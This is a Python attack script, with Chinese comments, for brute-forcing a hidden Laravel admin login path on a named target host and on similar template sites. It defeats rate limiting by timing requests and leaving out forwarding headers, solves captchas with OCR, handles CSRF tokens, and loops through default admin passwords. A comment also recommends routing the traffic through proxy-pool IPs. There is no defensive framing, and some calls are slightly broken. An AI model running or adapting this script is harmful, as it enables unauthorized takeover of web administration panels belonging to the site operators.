# -*- coding: utf-8 -*-
# Laravel 隐藏登录门：429 短时间窗节流的正确越过姿势（不发 XFF + 每次新 cid + 取页后 sleep>=8s）
# 适用: target183.example.com /admin/door-9f3k2p7xq8/login（同模板站群可换 TARGET/DOOR）
import time, re, sys, http.cookiejar, urllib.request, urllib.parse

TARGET = "https://target183.example.com"
DOOR = "/admin/door-9f3k2p7xq8/login"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"
# 需国内出口 IP；目标对部分国外 IP 有 CF 层干扰（SSL EOF），用代理池节点

cj = http.cookiejar.CookieJar
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.addheaders = [("User-Agent", UA)]

def get(url): # 注意：不要加 X-Forwarded-For / X-Real-IP，加了反而 429
 with op.open(url, timeout=20) as r:
 return r.read, r.getcode

def post_login(tok, name, pwd, cap):
 body = urllib.parse.urlencode({"_token": tok, "name": name, "password": pwd,
 "captcha": cap, "code": ""}).encode
 req = urllib.request.Request(TARGET + DOOR, data=body, method="POST")
 req.add_header("Content-Type", "application/x-www-form-urlencoded")
 req.add_header("X-Requested-With", "XMLHttpRequest")
 req.add_header("X-CSRF-TOKEN", tok)
 req.add_header("Referer", TARGET + DOOR)
 try:
 with op.open(req, timeout=20) as r:
 return r.getcode, r.read.decode("utf-8", "ignore")
 except urllib.error.HTTPError as e:
 return e.code, e.read.decode("utf-8", "ignore")

def ocr(data):
 import ddddocr
 return ddddocr.DdddOcr(show_ad=False).classification(data)

def one_round(name, pwd):
 # 1) 取页（这次 GET 已计入节流窗口）
 html, _ = get(TARGET + DOOR)
 html = html.decode("utf-8", "ignore")
 tok = (re.search(r'name="csrf-token"\s+content="([^"]+)"', html) or
 re.search(r'name="_token"\s+value="([^"]+)"', html)).group(1)
 cid = re.search(r'/captcha/flat\?([A-Za-z0-9]+)', html).group(1)
 # 2) 让节流窗口衰减，再取新验证码图（关键：间隔 >=8s）
 time.sleep(9)
 img, _ = get(TARGET + "/captcha/flat?" + cid)
 cap = ocr(img) # 实测识别率很高
 # 3) 单发 POST（不带 XFF）
 return post_login(tok, name, pwd, cap)

if __name__ == "__main__":
 name = sys.argv[1] if len(sys.argv) > 1 else "admin"
 for pwd in (sys.argv[2:] or ["admin", "admin123", "admin888"]):
 code, txt = one_round(name, pwd)
 print("[%s] %s -> %s" % (pwd, code, txt[:160]))
 # 422 验证码错误: 本轮 cid 已被消费/OCR 错 -> 下一轮会自动换新 cid
 # 422 用户名或密码错误: captcha 已过，口令错，继续
 # 其他: 命中或进 2FA
 time.sleep(1)
